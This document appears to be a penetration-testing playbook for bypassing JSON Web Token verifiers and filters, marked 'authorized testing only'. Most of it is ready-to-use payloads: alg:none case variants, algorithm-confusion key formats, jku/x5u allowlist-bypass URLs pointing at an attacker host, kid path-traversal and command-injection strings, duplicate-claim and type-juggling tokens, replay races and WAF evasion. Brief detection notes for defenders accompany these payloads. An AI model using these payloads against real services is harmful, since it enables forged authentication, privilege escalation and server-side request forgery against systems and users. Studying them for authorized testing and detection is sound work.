# JWT Verifier / Filter Bypass Playbook — `godmode-jwt`

Each bypass is tied to the specific verifier defense it defeats and the observable it leaves. Authorized testing only. The target is almost always a *verification-logic* flaw, not a payload-encoding WAF — so the "bypass" is making the server's verify path do the wrong thing.

---

## 1. `alg:none` filter bypasses

| Defeats | Technique |
|---|---|
| lowercase-only block (`if alg=="none"`) | `None`, `NONE`, `nOnE`, `NoNe` |
| exact-string match on header | reorder keys `{"typ":"JWT","alg":"none"}`, add whitespace, duplicate `alg` |
| "empty sig means invalid" | send a non-empty garbage third segment under `alg:none` |
| allowlist that forgot `none` was removable | strip `alg` entirely / `{"alg":null}` / `{"alg":""}` -> type confusion in dispatch |

## 2. Algorithm-confusion acceptance bypasses

```text
# Server rejects HS256 but the key store is shared across families:
- try HS384 / HS512 (same public key as the HMAC secret)
- byte-exactness of the public key: PEM with trailing \n, PEM without, DER, with/without the
  "-----BEGIN PUBLIC KEY-----" vs "-----BEGIN RSA PUBLIC KEY-----" (PKCS#1 vs PKCS#8) header
- if JWKS gives only n,e: derive BOTH PKCS#1 and PKCS#8 PEM and try each
- EdDSA/ES confusion: some libs map Ed25519 public key bytes as the HMAC key the same way
```
Leaves: a token whose `alg` differs from what the IdP issues; HMAC-verified token where RSA was expected.

## 3. `jku` / `x5u` host-allowlist bypasses

| Defeats | Payload |
|---|---|
| `startswith(trusted)` | `https://trusted.example.com.oast/jwks.json` |
| `contains(trusted)` | `https://oast/jwks.json?x=trusted.example.com` / `#trusted.example.com` |
| naive host parse (userinfo) | `https://trusted.example.com@oast/jwks.json` |
| URL parser vs HTTP fetcher differential | `https://trusted.example.com%2f..%2f@oast/`, backslash tricks, `\r\n` CRLF |
| strict allowlist but open redirect on trusted host | `jku=https://trusted/redirect?url=https://oast/jwks.json` |
| SSRF-filtered egress | host JWKS on an in-scope asset / cloud metadata / 127.0.0.1 variants |

Leaves: outbound JWKS fetch from the auth service to an unexpected host — the single best defender tell.

## 4. `kid` filter/sanitizer bypasses

```text
# path-traversal filters stripping "../":
....//....//dev/null          # nested, survives one-pass strip
..%2f..%2fdev%2fnull           # URL-encoded
..%252f..%252f                 # double-encoded (proxy decodes once)
# SQLi WAF on kid value: standard SQLi WAF bypass set (see godmode-sqli/bypasses.md)
#  - inline comments, case toggle, encoding; the sink is a string in a key-lookup query
# command-injection filters: $(...) vs `...` vs ;id vs |id vs newline injection
```

## 5. Claim / parser-differential bypasses

```text
# Duplicate claims — signer and app read different occurrences:
{"user":"low","user":"admin"}            # last-key-wins vs first-key-wins
# Unicode / case in role checks:
"role":"Admin"  "role":"ADMIN"  "role":"admin\u0000"   # if the check is case/suffix sensitive
# Type juggling:
"admin":"true"  "admin":1  "admin":[true]              # loose-typed backends coerce
# Nested where a scalar is expected:
"sub":{"toString":"admin"}                              # object where string expected
```

## 6. `exp` / replay-protection bypasses

```text
# exp enforced? try: remove exp, set exp far future (once you control the sig),
#   negative nbf, iat in the future, leeway abuse (servers allow clock skew — stack several).
# Single-use jti? replay the same token across parallel requests (race) before jti is recorded
#   -> single-packet attack (see godmode-race-condition).
```

## 7. Transport / WAF-layer (getting the token past a front proxy)

```text
# A WAF rarely inspects JWT internals, but if it blocks on header values:
- move the token between Authorization header <-> cookie <-> body param (whichever the WAF ignores)
- base64url has no +/ or =, so signature-based WAFs rarely match; split across HTTP/2 frames if needed
- for the SSRF (jku/x5u) fetch, standard SSRF egress bypasses apply (see godmode-ssrf)
```

## Detection note (for the report)
Tie each working bypass to what the verifier/monitoring did or didn't catch: `alg` mismatch vs issuer policy, outbound JWKS fetch to a new host, a token verified by the wrong key family, duplicate-claim tokens, or tokens valid past issuer-expected lifetimes. A silent forgery accepted by the server *is* the finding — capture the exact broken check.
